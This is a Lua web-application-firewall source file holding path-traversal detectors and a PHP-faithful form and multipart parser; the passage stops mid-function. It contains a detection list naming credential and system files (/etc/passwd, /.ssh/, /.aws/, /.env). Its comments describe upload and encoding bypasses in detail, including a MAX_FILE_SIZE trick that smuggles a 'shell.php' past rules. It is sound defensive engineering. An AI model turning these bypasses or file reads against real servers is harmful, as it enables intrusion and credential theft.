-- /var/lib/cfm/lua/cfm_waf_detectors.lua (CFM-managed canonical location)
--
-- The 32 detect_* functions and a handful of detector-scoped helpers.
-- Split out of cfm_waf.lua to keep the engine module readable; behaviour
-- is identical to the inlined form.
--
-- Initialisation: cfm_waf.lua calls _M.init(CFG, util) once at module
-- load. CFG and the named util helpers are then available as upvalues
-- to every detector. Late-binding upvalues mean detector function bodies
-- can be defined before init() runs (Lua reads upvalues at call time).
--
-- Public surface: each detector is exported as _M.detect_<name>. Internal
-- helpers (is_known_legit_xmlrpc, etc.) stay local to this module, except
-- auth_endpoint_tag, the one list of login endpoints, which log-cfm.lua also
-- reads (the login-outcome column, docs/webdetector-signals-v2.md).

local _M = {}

-- Late-bound upvalues populated by _M.init().
local CFG, util
-- The %XX decoder is pure (no CFG), so it is bound at load: the paths that
-- use it (the PHP form reader, the filename*= check) work before _M.init and
-- with a partial util alike.
local url_decode_once = require("cfm_waf_util").url_decode_once
_M.trim_ows = require("cfm_waf_util").trim_ows -- a field: the chunk is at Lua's 200 locals
local shd = require "cfm_shdict" -- counters: never dict:incr(key, n, init) (see cfm_shdict.lua)
local has, header_string, lower, cap, count_occurs, has_long_b64_blob,
      is_known_legit_php_upload_endpoint, score_obfuscation_blob, begins,
      normalize, strip_sql_comments, scan_str,
      strip_host_port, is_ipv4_literal, is_ipv6_literal, body_budget

-- has/lower are pure (cfm_waf_util requires nothing), so they are bound at
-- load as well: _M.auth_endpoint_tag is called by log-cfm.lua, which can run
-- in a worker before cfm_waf has called init(). init() rebinds them to the
-- same functions.
do
  local ok, u = pcall(require, "cfm_waf_util")
  if ok and type(u) == "table" then has, lower = u.has, u.lower end
end

function _M.init(cfg, u)
  CFG  = cfg
  util = u
  has                                = u.has
  header_string                      = u.header_string
  lower                              = u.lower
  cap                                = u.cap
  count_occurs                       = u.count_occurs
  has_long_b64_blob                  = u.has_long_b64_blob
  is_known_legit_php_upload_endpoint = u.is_known_legit_php_upload_endpoint
  score_obfuscation_blob             = u.score_obfuscation_blob
  begins                             = u.begins
  normalize                          = u.normalize
  strip_sql_comments                 = u.strip_sql_comments
  scan_str                           = u.scan_str
  strip_host_port                    = u.strip_host_port
  is_ipv4_literal                    = u.is_ipv4_literal
  is_ipv6_literal                    = u.is_ipv6_literal
  body_budget                        = u.body_budget
end

-- ─────────────────────────────────────────────────────────────────────────────
-- BLOCK-CLASS DETECTORS
-- ─────────────────────────────────────────────────────────────────────────────

-- Sensitive-sink keywords used by the single-`../` confirmation branch
-- below. Substring match against the scan buffer (already lowercased and
-- double-decoded by scan_str). Every real-attack traversal hit observed
-- across mars/virgo/orion (2026-05-05 → 2026-05-11, 23,352-event sample)
-- contains at least one of these tokens; legitimate `../` use in CMS-
-- generated URLs (e.g. phpThumb `?src=../images/...`) does not.
local TRAVERSAL_SENSITIVE_SINKS = {
  "/etc/passwd", "/etc/shadow", "/proc/self", "/boot.ini",
  "wp-config", "configuration.php", "config.inc.php", "settings.php",
  "pearcmd", "xmlrpc.php",
  "/.ssh/", "/.aws/", "/.git/config", "/.env",
  "win.ini", "system32",
}

function _M.detect_traversal(uri, args, _s)
  local s = _s or scan_str(uri, args)

  -- Strong, unconditional signals — never legitimate in any request.
  if has(s, "%00") or has(s, "\x00") then return true end

  -- Triple-URL-encoded path-separator variants survive scan_str's
  -- double-decode and are sometimes used to bypass single-decode WAFs.
  if has(s, "..%2f")   or has(s, "..%5c")   then return true end
  if has(s, "%2e%2e/") or has(s, "%2e%2e\\") then return true end

  -- Plain `../` or `..\` — must be exactly two dots. A run of three or
  -- more dots (FB share-debug bot URIs like `/.../<x>`, ellipsis-style
  -- CMS slugs like `/pro.../blouzaki-t-shirt-craft/`) is not traversal
  -- and must not match.  Lua patterns: a non-dot byte followed by two
  -- dots and a separator, OR `../` / `..\` at the start of scan.
  local has_dotdot =
       string.find(s, "[^.]%.%./",  1, false)
    or string.find(s, "^%.%./",     1, false)
    or string.find(s, "[^.]%.%.\\", 1, false)
    or string.find(s, "^%.%.\\",    1, false)
  if not has_dotdot then return false end

  -- Multi-hop traversal — `../../` or `..\..\` is always an attack.
  if string.find(s, "%.%./%.%./",   1, false) then return true end
  if string.find(s, "%.%.\\%.%.\\", 1, false) then return true end

  -- Single `../` only fires when paired with a sensitive sink. This
  -- preserves every real-attack hit (wp-config, /etc/passwd, pearcmd,
  -- xmlrpc.php LFI, RevSlider, etc.) while suppressing benign single
  -- `../` use such as phpThumb `?src=../images/products/foo.jpg`.
  for i = 1, #TRAVERSAL_SENSITIVE_SINKS do
    if has(s, TRAVERSAL_SENSITIVE_SINKS[i]) then return true end
  end

  return false
end

-- Rule 103 — a `..` segment in the RAW request path.
--
-- The WAF's `uri` is ngx.var.uri: nginx has already percent-decoded it and
-- RESOLVED its dot-segments, so `/a/%2e%2e/b` and `/a/../b` both reach
-- detect_traversal as `/b`. The origin, however, receives the raw
-- $request_uri (proxy_pass without a URI part forwards it verbatim), and an
-- application that routes on REQUEST_URI — WordPress pretty permalinks, whose
-- rewrite turns the path into the `pagename` query var (CVE-2026-87902) — sees
-- the traversal the WAF never did. This closes that blind spot for every
-- traversal, not just the one CVE.
--
-- Matches only a segment that is EXACTLY `..` (after the same double decode
-- scan_str applies, `\` folded to `/`), so `...` / `pro...` slugs and
-- `file..ext` names are not hits. Browsers and HTTP libraries remove dot
-- segments before sending (RFC 3986 §5.2.4); a raw `..` segment is a client
-- that deliberately kept it. The query string is out of scope here — rule 101
-- and rule 10017 already scan the raw args. `raw_uri` is nil for callers that
-- do not pass ctx.raw_uri (the panel gate), which keeps this rule inert there.
function _M.detect_raw_path_dotdot(raw_uri)
  if not raw_uri or raw_uri == "" then return nil end
  local q = raw_uri:find("?", 1, true)
  local p = q and raw_uri:sub(1, q - 1) or raw_uri
  -- Fast path: a dot-dot needs a literal `..` or an encoded dot (`%2e`, or
  -- `%252e` double-encoded). A bare `%` is NOT enough to pay for the decode —
  -- percent-encoded Greek/UTF-8 slugs are a large share of fleet paths.
  if not p:find("..", 1, true) and not p:find("%%2[eE]") and not p:find("%%252[eE]") then
    return nil
  end
  -- Same per-side request-line budget scan_str uses (audit F30).
  local n = tonumber(CFG.uri_scan_len or CFG.max_scan_len)
  if not n or n < 1 then n = 2048 end
  local s = normalize(cap(p, n)):gsub("\\", "/")
  if s:find("/%.%./") or s:find("/%.%.$") then return "RAW_PATH" end
  return nil
end

-- True when a (decoded, lowercased) value contains a path segment that is
-- exactly `..` — the check core's own validate_file() applies to template
-- names and that get_page_template() skipped for `pagename`.
local function has_dotdot_segment(v)
  local s = "/" .. v:gsub("\\", "/") .. "/"
  return s:find("/%.%./") ~= nil
end

-- The name PHP registers a decoded request variable under, as
-- php_register_variable_ex() (PHP 8) builds it: the name ends at a NUL,
-- leading SPACES (only) go, ` ` and `.` become `_`, and an array name ends at
-- its first `[`. A `[` with no `]` after it becomes `_` instead, and from there
-- on every ` `, `.` and `[` becomes `_` too. Callers that compare case-
-- insensitively lowercase first.
local function php_var_name(k)
  local z = k:find("\0", 1, true)
  if z then k = k:sub(1, z - 1) end
  k = k:gsub("^ +", "")
  local b = k:find("[", 1, true)
  if not b then return (k:gsub("[ %.]", "_")) end
  local base = k:sub(1, b - 1):gsub("[ %.]", "_")
  if k:find("]", b + 1, true) then return base end
  return base .. "_" .. k:sub(b + 1):gsub("[ %.%[]", "_")
end

-- ── PHP request-field reader (rules 10017, 10018/10019/10020) ───────────────
-- The form fields PHP registers in $_GET / $_POST, read the way PHP 8 reads
-- them, so a request PHP serves cannot hide a field from a rule by a spelling
-- the edge reads differently. Each step mirrors the C source it names, and
-- scripts/tests/php_request_fields_oracle.py checks the reader against a real
-- PHP (php -S) on a corpus of crafted bodies. Over-reading is the safe
-- direction; under-reading is a bypass. Every scan is linear in the input.

-- application/x-www-form-urlencoded decode (php_url_decode): `+` is a space,
-- %XX a byte (cfm_waf_util's url_decode_once), a malformed % stays literal.
local function _form_unescape(s)
  return url_decode_once((s:gsub("%+", " ")))
end

-- Each `k=v` pair of a form-encoded string, split on `&` (empty pairs
-- skipped, a bare `key` is an empty value), as add_post_var does.
-- fn(name, value, src, enc) gets the decoded key, the value (still url-encoded
-- when enc is true, so a caller decodes only the values it keeps) and "args"
-- / "body". A key without `%` or `+` is used as is (decoding is the identity).
local function each_form_pair(s, src, fn)
  for part in s:gmatch("[^&]+") do
    local eq = part:find("=", 1, true)
    local k, v
    if eq then k, v = part:sub(1, eq - 1), part:sub(eq + 1) else k, v = part, "" end
    if k:find("[%%+]") then k = _form_unescape(k) end
    fn(k, v, src, true)
  end
end

-- The same pairs as { key, value }, both decoded.
local function _form_pairs(s, out)
  each_form_pair(s, nil, function(k, v)
    out[#out + 1] = { k, _form_unescape(v) }
  end)
  return out
end

-- The media type SAPI picks the POST body parser by: the Content-Type up to
-- its first `;`, `,` or space, lowercased (sapi_read_post_data). A parameter
-- that merely mentions another type does not change the parser.
local function php_media_type(ct_raw)
  return lower((ct_raw or ""):match("^[^;, ]*"))
end

-- php_ap_getword: s from i up to the first `stop` outside a '…' / "…" quote
-- (a backslash before the quote char skips both). Returns the word and the
-- index after the stop, skipping every consecutive stop (`name==x`, `;;`).
local GETWORD_CLASS = { [";"] = "[;\"']", ["="] = "[=\"']" }
local function php_ap_getword(s, i, stop)
  local n, j = #s, i
  while j <= n do
    local k = s:find(GETWORD_CLASS[stop], j)
    if not k then break end
    local c = s:sub(k, k)
    if c == stop then
      local e = k
      while s:sub(e + 1, e + 1) == stop do e = e + 1 end
      return s:sub(i, k - 1), e + 1
    end
    local p = k + 1
    while true do
      local q = s:find(c, p, true)
      if not q then return s:sub(i), n + 1 end
      p = q + 1
      if s:sub(q - 1, q - 1) ~= "\\" then break end
    end
    j = p
  end
  return s:sub(i), n + 1
end

-- php_ap_getword_conf + substring_conf: the parameter value. Leading
-- whitespace skipped; a quoted value runs to the first unescaped quote, an
-- unquoted one to the next whitespace; `\\` and (quoted) `\<quote>` yield the
-- escaped char.
local function php_ap_getword_conf(s, i)
  i = s:find("%S", i)
  if not i then return "" end
  local q = s:sub(i, i)
  local str, cls
  if q == '"' or q == "'" then
    str, cls = s:sub(i + 1), "[\\" .. q .. "]"
  else
    str, cls, q = s:match("^%S*", i), "\\", nil
  end
  local out, j, n = {}, 1, #str
  while j <= n do
    local k
    if q then k = str:find(cls, j) else k = str:find(cls, j, true) end
    if not k then out[#out + 1] = str:sub(j); break end
    out[#out + 1] = str:sub(j, k - 1)
    local c = str:sub(k, k)
    if c == q then break end
    local nx = str:sub(k + 1, k + 1)
    if nx == "\\" or (q and nx == q) then
      out[#out + 1] = nx; j = k + 2
    else
      out[#out + 1] = c; j = k + 1
    end
  end
  return table.concat(out)
end

-- The multipart boundary as rfc1867.c finds it: the first `boundary` (case-
-- sensitive, else case-insensitive), the first `=` after it, then a quoted
-- value or the run up to `,` / `;`.
local function php_mp_boundary(ct_raw)
  local s = ct_raw:find("boundary", 1, true) or lower(ct_raw):find("boundary", 1, true)
  if not s then return nil end
  local eq = ct_raw:find("=", s + 8, true)
  if not eq then return nil end
  local rest = ct_raw:sub(eq + 1)
  if rest:sub(1, 1) == '"' then
    local q = rest:find('"', 2, true)
    return q and rest:sub(2, q - 1) or nil
  end
  return rest:match("^[^,;]*")
end

-- rfc1867.c reads lines through a FILLUNIT (5120-byte) buffer: a line longer
-- than that comes back in 5120-byte pieces (so a header padded to exactly
-- that length starts a NEW header line), a line is a C string (cut at NUL),
-- one CR before the LF is dropped, and a last line without an LF is lost.
-- Returns the line and the index after it, or nil.
local MP_FILLUNIT = 5120
local function mp_get_line(b, p, n)
  if p > n then return nil end
  local lim = p + MP_FILLUNIT - 1
  local le = b:find("\n", p, true)
  local line, nxt
  if le and le <= lim then
    local e = le - 1
    if e >= p and b:byte(e) == 13 then e = e - 1 end
    line, nxt = b:sub(p, e), le + 1
  elseif n - p + 1 >= MP_FILLUNIT then
    -- A piece is cut at a NUL below: find it first and copy only what is
    -- kept (the piece is bounded, so this search is too). Not in the LF
    -- branch, where the search would run past the line, quadratic on a
    -- body of short NUL-free lines.
    local z = b:find("\0", p, true)
    line, nxt = b:sub(p, (z and z <= lim) and z - 1 or lim), lim + 1
  else
    return nil
  end
  local z = line:find("\0", 1, true)
  if z then line = line:sub(1, z - 1) end
  return line, nxt
end

-- Multipart, part by part as rfc1867.c registers them. find_boundary skips
-- lines until one EQUAL to `--<boundary>`; multipart_buffer_headers reads
-- lines to a blank one (or the end): a line starting with whitespace, or with
-- no `:`, continues the previous header; the FIRST Content-Disposition (any
-- case) is the one read, its `name` the LAST `name=` parameter. A part with a
-- `filename` goes to $_FILES; one with neither name nor filename ends the
-- parse ("Mime headers garbled"). A value runs to the next "\n--<boundary>",
-- one CR before it dropped. fn(name, value) runs once per field, in order;
-- on_file(filename, name, s, e), when given, once per file part PHP registers
-- (its bytes are b[s..e]). fn may be nil: no field value is then copied.
--
-- Where the parse goes on after a part. PHP reads a part's bytes up to the
-- next "\n--<boundary>" (php_ap_memstr) and then runs find_boundary, so this
-- jumps there too — but only for a part PHP reads. A file part with an empty
-- filename (UPLOAD_ERR_NO_FILE), or one past max_file_uploads, is not read:
-- find_boundary then scans line by line from the end of its headers, so a
-- boundary line right there opens the next part. Jumping missed that part: a
-- `shell.php` name split over a continuation line, right after an empty file
-- part, passed rule 401 (checked against PHP 8.3.6). Such a part is now
-- followed line by line, and so are a file part whose name PHP refuses
-- (mp_upload_name_ok) and every file part after it. max_file_uploads is a per-host setting: the parse
-- assumes PHP's default (MP_MAX_FILE_UPLOADS, also cPanel's), and when a body
-- holds more non-empty file parts than that it is read a second time as if
-- every one were kept, the two reads joined (a field or file may then be
-- reported twice). A host whose limit sits between the two, or below 20, can
-- still be read differently from PHP past its limit.
--
-- A kept file can also be cut short: an earlier field named MAX_FILE_SIZE
-- (any case, attacker-chosen) makes PHP cancel the upload once it has read
-- more than that, and find_boundary then resumes from wherever the read
-- stopped (about 10 KB in, then FILLUNIT steps) — not at a line PHP's jump or
-- this scan would reach. A `shell.php` part placed there was stored by PHP
-- and seen by no rule (checked against PHP 8.3.6). Rather than copy PHP's
-- buffer arithmetic, a body where that can happen is read once more part by
-- part from EVERY boundary line in it (multipart_rescue), which reaches any
-- resume point; it can only add parts. Not modelled: file_uploads=Off (PHP
-- then skips every file part; no $_FILES exist, but a field right after one
-- is missed here) and an upload_max_filesize / post_max_size cut inside the
-- window (those limits are far above it).
local MP_MAX_FILE_UPLOADS = 20
-- rfc1867.c skips a file part whose name has unbalanced brackets, or a `]`
-- followed by anything but `[` ("never repair potential malicious user
-- input"). An anonymous file (no name) is named by PHP and kept.
local function mp_upload_name_ok(name)
  if not name then return true end
  local c = 0
  for i = 1, #name do
    local ch = name:sub(i, i)
    if ch == "[" then
      c = c + 1
    elseif ch == "]" then
      c = c - 1
      local nx = name:sub(i + 1, i + 1)
      if nx ~= "" and nx ~= "[" then return false end
    end
    if c < 0 then return false end
  end
  return c == 0
end
-- One part's headers, read as multipart_buffer_headers reads them, from p
-- (just past its boundary line) to a blank line or the end; at most
-- max_lines lines when given. Returns p after them; whether the part has a
-- Content-Disposition (the FIRST one, any case, with its continuations) and
-- its LAST `name=` and `filename=` parameters; and the header lines read.
local function mp_part_head(b, p, n, max_lines)
  local hdrs, cur, lines = {}, nil, 0
  while true do
    local l, np = mp_get_line(b, p, n)
    if not l then break end
    p = np
    if l == "" then break end
    lines = lines + 1
    if max_lines and lines > max_lines then break end
    local c1 = l:sub(1, 1)
    local colon = (not c1:find("^%s")) and l:find(":", 1, true)
    if colon then
      cur = { k = lower(l:sub(1, colon - 1)), v = { (l:sub(colon + 1):gsub("^%s+", "")) } }
      hdrs[#hdrs + 1] = cur
    elseif cur then
      cur.v[#cur.v + 1] = l
    end
  end
  local cd
  for _, h in ipairs(hdrs) do
    if h.k == "content-disposition" then cd = table.concat(h.v); break end
  end
  if not cd then return p, false, nil, nil, lines end
  local name, filename
  local i = cd:find("%S") or #cd + 1
  while i <= #cd do
    local pair
    pair, i = php_ap_getword(cd, i, ";")
    i = cd:find("%S", i) or #cd + 1
    if pair:find("=", 1, true) then
      local key, j = php_ap_getword(pair, 1, "=")
      local lk = lower(key)
      if lk == "name" then name = php_ap_getword_conf(pair, j)
      elseif lk == "filename" then filename = php_ap_getword_conf(pair, j) end
    end
  end
  return p, true, name, filename, lines
end

-- A value part's bytes from p, as php_ap_memstr cuts them: to the next
-- "\n--<bnd>" (bound), one CR before it dropped. It also matches a boundary
-- PREFIX that runs to the end of the body ("\n", "\n--", ...): a last value
-- is cut there too. nextb holds one LF (its first byte), so only the body's
-- last LF can start such a prefix: one comparison.
-- lastlf, when given, is the index of the body's last LF (or false): a
-- caller cutting many values from one body finds it once, not per value.
local function mp_value(b, p, n, nextb, bound, lastlf)
  local cut = bound
  if not cut then
    local k
    if lastlf == nil then k = b:find("\n[^\n]*$", p)
    elseif lastlf and lastlf >= p then k = lastlf end
    if k and n - k + 1 < #nextb and nextb:sub(1, n - k + 1) == b:sub(k) then cut = k end
  end
  local v = b:sub(p, (cut or n + 1) - 1)
  if cut and v:sub(-1) == "\r" then v = v:sub(1, -2) end
  return v
end

-- MAX_FILE_SIZE as rfc1867.c reads it: strtoll of the field's value.
local function mp_strtoll(v)
  return tonumber((v or ""):match("^%s*([+-]?%d+)")) or 0
end

-- Returns the non-empty file parts seen and whether a kept file may have been
-- cut short by an earlier MAX_FILE_SIZE field (see each_multipart_field).
-- stat, when given, is filled with how the parse ended (rule 10033): parts =
-- the boundary lines PHP opened a part at; stop = "garbled" (a part with a
-- Content-Disposition but neither name nor filename: PHP stops there, "Mime
-- headers garbled", and leaves the rest of the body unread; checked against
-- PHP 8.3.6) or "end"; at = the index just past that garbled part's headers.
local function multipart_parse(b, ct_raw, fn, on_file, max_uploads, stat)
  local bnd = php_mp_boundary(ct_raw)
  if not bnd then return 0, false end -- an EMPTY boundary is valid to PHP: parts split on `--` lines
  local B, nextb = "--" .. bnd, "\n--" .. bnd
  local n, p = #b, 1
  local uploads, mfs, cut_short, refused = 0, 0, false, false
  while true do
    local line
    repeat
      line, p = mp_get_line(b, p, n)
      if not line then
        if stat then stat.stop = "end" end
        return uploads, cut_short
      end
    until line == B
    if stat then stat.parts = (stat.parts or 0) + 1 end
    local has_cd, name, filename
    p, has_cd, name, filename = mp_part_head(b, p, n)
    if has_cd then
      if not name and not filename then
        if stat then stat.stop, stat.at = "garbled", p end
        return uploads, cut_short
      end
      local bound = b:find(nextb, p, true)
      -- The file's bytes are b[p .. (bound or n + 1) - 1], CR before the
      -- boundary included (a scanner over-reading one byte is harmless).
      if filename and on_file then on_file(filename, name, p, (bound or n + 1) - 1) end
      if name and not filename and name ~= "" then
        local is_mfs = lower(name) == "max_file_size"
        if fn or is_mfs then
          local v = mp_value(b, p, n, nextb, bound)
          if fn then fn(name, v) end
          if is_mfs then mfs = mp_strtoll(v) end
        end
      end
      local kept = true
      if filename then
        -- skip_upload: "never repair potential malicious user input". PHP
        -- never clears it: no file after that one is read either.
        refused = refused or not mp_upload_name_ok(name)
        if refused then
          kept = false
        elseif filename == "" then
          kept = false
        else
          uploads = uploads + 1
          kept = uploads <= max_uploads
          if kept and mfs ~= 0 and (bound or n + 1) - p > mfs then cut_short = true end
        end
      end
      if kept then p = bound or n + 1 end -- else: line by line from here
    end
  end
end

-- Every "--<bnd>" that starts a line PHP could read from ANY resume point:
-- the line from there, read as find_boundary reads it (mp_get_line: one CR
-- dropped before the LF, cut at a NUL, a long line in 5120-byte pieces), is
-- equal to --<bnd>. visit(p) gets the index where the next line starts —
-- after the LF, or 5120 bytes on for a NUL-cut piece — and stops the walk
-- by returning true. Each hit moves the search on by at least one byte; the
-- cost per hit is the visitor's (bounded by its header-line cap).
local function mp_boundary_lines(b, bnd, visit)
  local B = "--" .. bnd
  local n, pos, last = #b, 1, nil
  while true do
    local s = b:find(B, pos, true)
    if not s then return end
    -- The line read from s can equal B only when the byte after B ends it
    -- (LF, CR before an LF, a NUL) or B is exactly one 5120-byte piece: an
    -- exact pre-filter, so each other hit costs no line copy (an empty
    -- boundary makes every "--" a hit).
    local c = b:byte(s + #B)
    if c == 10 or c == 13 or c == 0 or #B == MP_FILLUNIT then
      local l, hs = mp_get_line(b, s, n)
      -- Several hits on one line share its next line: read its part once.
      if l == B and hs ~= last then
        last = hs
        if visit(hs) then return end
      end
    end
    pos = s + 1
  end
end

-- After a MAX_FILE_SIZE cut: every part that starts at a boundary line, read
-- on its own (fields and files reported again, at most ones PHP never saw).
-- Each reads at most 17 header lines (a body of boundary lines would cost
-- 64 x more otherwise): a part hiding its Content-Disposition below 16 header
-- lines is left to rule 10021 (PART_HEADERS), which reads every boundary line
-- too — so where 10021 is excluded or below block, such a part (a file for
-- 401 / 10016, a field for 10017-10020) after a MAX_FILE_SIZE cut is missed.
--
-- What is read and reported here is bounded (parts that follow one another stay
-- well under it); a body past the bound is refused by rule 10021 (OVERLAP):
-- returns true then.
local MP_RESCUE_MAX_LINES = 17
local function multipart_rescue(b, ct_raw, fn, on_file)
  local bnd = php_mp_boundary(ct_raw)
  if not bnd then return end
  local nextb, n = "\n--" .. bnd, #b
  -- Per-body caches, so each part costs its own bytes, not the body's: the
  -- next "\n--<bnd>" at or after p (a forward cursor; the visits move
  -- forward), and the body's last LF for mp_value.
  local nb_at, nb_from, nb_none = nil, 0, nil
  local function next_bound(p)
    if nb_none and p >= nb_none then return nil end
    if not (nb_at and nb_at >= p and nb_from <= p) then
      nb_at, nb_from = b:find(nextb, p, true), p
      if not nb_at then nb_none = p end
    end
    return nb_at
  end
  local lastlf = b:find("\n[^\n]*$") or false
  local left, over = 3 * n + 8192, false
  mp_boundary_lines(b, bnd, function(hs)
    local p, has_cd, name, filename = mp_part_head(b, hs, n, MP_RESCUE_MAX_LINES)
    left = left - (p - hs)
    if left < 0 then over = true; return true end
    if not has_cd or (not name and not filename) then return false end
    local bound = next_bound(p)
    left = left - ((bound or n + 1) - p) - 32
    if left < 0 then over = true; return true end
    if filename and on_file then on_file(filename, name, p, (bound or n + 1) - 1) end
    if fn and name and not filename and name ~= "" then fn(name, mp_value(b, p, n, nextb, bound, lastlf)) end
    return false
  end)
  return over
end

-- Returns true when the body was read more than once (the reads joined), and
-- whether the rescue stopped at its limit (parts inside one another).
-- The reads of the last body are kept and replayed in order: several rules
-- walk the same multipart body (php_request_fields, 10030, 10029, the
-- webshell field scan, the file parts), and each read of a many-part body
-- costs milliseconds. The parse depends on (b, ct_raw) only and ignores what
-- the callbacks return. Lua strings are interned, so the key test is cheap.
-- Until the worker's next multipart body the cache holds that body, a copy of
-- each field value and one small table per part (about twice the body, which
-- the body budget bounds); values are always cut, even for a caller with no fn.
local each_multipart_field
do
local MPF = {}  -- body, ct, events, again, over (in a block: the chunk is at Lua's 200 locals)
function each_multipart_field(b, ct_raw, fn, on_file)
  if not (b == MPF.body and ct_raw == MPF.ct) then
    local ev = {}
    local function rec_field(name, v) ev[#ev + 1] = { false, name, v } end
    local function rec_file(fname, name, s, e) ev[#ev + 1] = { true, fname, name, s, e } end
    local uploads, cut_short = multipart_parse(b, ct_raw, rec_field, rec_file, MP_MAX_FILE_UPLOADS)
    local again, over = false, false
    if uploads > MP_MAX_FILE_UPLOADS then
      local _, c2 = multipart_parse(b, ct_raw, rec_field, rec_file, math.huge)
      cut_short, again = cut_short or c2, true
    end
    if cut_short then over = multipart_rescue(b, ct_raw, rec_field, rec_file); again = true end
    MPF.body, MPF.ct, MPF.events, MPF.again, MPF.over = b, ct_raw, ev, again, over
  end
  -- read before the replay: a callback that walked another body would
  -- replace MPF (the loop keeps its own `ev`)
  local ev, again, over = MPF.events, MPF.again, MPF.over
  for i = 1, #ev do
    local x = ev[i]
    if x[1] then
      if on_file then on_file(x[2], x[3], x[4], x[5]) end
    elseif fn then
      fn(x[2], x[3])
    end
  end
  return again, over
end
end
-- For the oracle test: whether each_multipart_field joins several reads of
-- this body (then it may report more than PHP registered, never less).
function _M.php_multipart_joined(body, ct_raw)
  return each_multipart_field(body or "", ct_raw or "", nil, nil)
end

-- Every form field PHP registers: the query string ($_GET), then, for a POST
-- only, a urlencoded or multipart body ($_POST) chosen by the media type.
-- The Content-Type PHP sees: Apache joins a repeated request header with ", "
-- before handing it to PHP, so a second Content-Type line can carry the
-- boundary (header_string would read the first only).
-- Apache also trims the spaces and tabs around each line (mod_php and PHP-FPM,
-- measured 2026-12-22), while nginx keeps a tab, and in HTTP/2 / 3 a space:
-- untrimmed, one tab after the boundary or the media type and no rule here
-- read a file or a field of a body PHP parsed. waf_request_headers trims every
-- header for the live checks; here too, for a caller with its own table.
local function php_content_type(headers)
  local v = headers and (headers["Content-Type"] or headers["content-type"])
  if type(v) == "table" then
    local parts = {}
    for _, s in ipairs(v) do
      s = type(s) == "string" and _M.trim_ows(s) or ""
      if s ~= "" then parts[#parts + 1] = s end
    end
    return table.concat(parts, ", ")
  end
  return type(v) == "string" and _M.trim_ows(v) or ""
end

-- The file parts PHP registers in a multipart body, as { filename, s, e }
-- (bytes body[s..e]). Rules 401, 402 and 415 read them: the last parse is kept
-- (Lua strings are interned, so the key test is a pointer compare).
-- The same parse also keeps every part name PHP joined (fields and file
-- parts, lowercased) for rule 10024, so a multipart body is parsed once.
local fp_body, fp_ct, fp_parts, fp_names
local function php_multipart_parse(body, ct_raw)
  if body == fp_body and ct_raw == fp_ct then return fp_parts, fp_names end
  local parts, names = {}, {}
  each_multipart_field(body, ct_raw, function(name)
    names[lower(name)] = true
  end, function(fname, name, s, e)
    parts[#parts + 1] = { fname, s, e }
    if name then names[lower(name)] = true end
  end)
  fp_body, fp_ct, fp_parts, fp_names = body, ct_raw, parts, names
  return parts, names
end
local function php_file_parts(body, ct_raw)
  return (php_multipart_parse(body, ct_raw))
end
-- The file names php_file_parts sees (raw, as sent), for the oracle test.
function _M.php_file_names(body, ct_raw)
  local out = {}
  for _, f in ipairs(php_file_parts(body, ct_raw)) do out[#out + 1] = f[1] end
  return out
end

-- skip(s), when given, may rule a whole urlencoded source (the query string,
-- a urlencoded body) out before it is split; a multipart body is always read.
local function each_request_field(method, args, body, headers, fn, skip)
  if args and args ~= "" and not (skip and skip(args)) then each_form_pair(args, "args", fn) end
  if method ~= "post" or not body or body == "" then return end
  local ct_raw = php_content_type(headers)
  local mt = php_media_type(ct_raw)
  if mt == "multipart/form-data" then
    each_multipart_field(body, ct_raw, function(k, v) fn(k, v, "body", false) end)
  elseif mt == "application/x-www-form-urlencoded" and not (skip and skip(body)) then
    each_form_pair(body, "body", fn)
  end
end

-- The fields the rules read (10017 pagename; 10018/10019/10020 the rest).
_M.PHP_FIELDS_WANT = {
  pagename = true, action = true, string_ids = true, ["trp-edit-translation"] = true,
  user_login = true, wc_reset_password = true, ["woocommerce-lost-password-nonce"] = true,
  changeit = true, changeit2 = true, rest_route = true, _method = true, option_page = true, tab = true,  -- rule 503
  results = true,  -- rule 10034
  callback = true,  -- rule 10036
}

-- want_hints(want): for each wanted name, the literal pieces any key PHP
-- registers under it must contain once url-decoded and lowercased. php_var_name
-- only drops leading spaces, cuts at NUL or `[`, and turns ` `, `.` and `[`
-- into `_`, so every piece between the name's `_`s survives in the key as is
-- (`string_ids` <- `string.ids`, `string ids`, `string[ids`).
local function want_hints(want)
  local h = {}
  for name in pairs(want) do
    local parts = {}
    for p in name:gmatch("[^_]+") do parts[#parts + 1] = p end
    h[#h + 1] = parts
  end
  return h
end

local function holds_hint(d, hints)
  for _, parts in ipairs(hints) do
    local all = true
    for _, p in ipairs(parts) do
      if not d:find(p, 1, true) then all = false; break end
    end
    if all then return true end
  end
  return false
end

-- A urlencoded source can hold a wanted key only if its decoded, lowercased
-- text holds all the pieces of some wanted name: one decode (only when the
-- source has `%` or `+`) and a few plain finds instead of splitting thousands
-- of pairs (a 64 KB query string). Only a source past SOURCE_PREFILTER_MIN
-- bytes is checked: a short one is split as cheaply, and a source that does
-- name a field would pay both.
local SOURCE_PREFILTER_MIN = 4096
local function source_lacks(hints)
  return function(s)
    if #s < SOURCE_PREFILTER_MIN then return false end
    return not holds_hint(lower(s:find("[%%+]") and _form_unescape(s) or s), hints)
  end
end

-- name (as PHP registers it, php_var_name) -> EVERY value it was sent with,
-- in order, and t.srcs[i] = "args" / "body" for each. Rules test "any value",
-- not PHP's last: PHP stops registering at max_input_vars (1000 by default),
-- so a trailing duplicate a rule read as the last would be a decoy PHP never
-- saw. With `want` (a set of lowercase names) only those are kept, under the
-- LOWERCASED name (PHP keys are case-sensitive: `ACTION` over-reads, the safe
-- side), and only their values are decoded: a body of thousands of pairs then
-- costs a split and a find per pair.
function _M.php_request_fields(method, args, body, headers, want)
  local f = {}
  each_request_field(method, args, body, headers, function(k, v, src, enc)
    local name = k:find("[%z %.%[]") and php_var_name(k) or k
    if want then
      name = lower(name)
      if not want[name] then return end
    end
    if enc and v:find("[%%+]") then v = _form_unescape(v) end
    local t = f[name]
    if not t then t = { srcs = {} }; f[name] = t end
    t[#t + 1] = v
    t.srcs[#t] = src
  end, want and source_lacks(want_hints(want)))  -- hints from `want` as it is now: never stale
  return f
end

-- The query string without every field PHP registers as `name` (decoded,
-- php_var_name: `add.to.cart` is not `add-to-cart`, `add-to-cart[]` is). The
-- kept pairs stay as the client sent them, in order. Returns the new query
-- and how many pairs were dropped. Rule 530's redirect (cfm.lua) strips
-- `add-to-cart` with it, through the same reader the rule detected it with.
function _M.query_without_field(args, name)
  if not args or args == "" then return "", 0 end
  local kept, dropped = {}, 0
  for part in args:gmatch("[^&]+") do
    local eq = part:find("=", 1, true)
    local k = eq and part:sub(1, eq - 1) or part
    if k:find("[%%+]") then k = _form_unescape(k) end
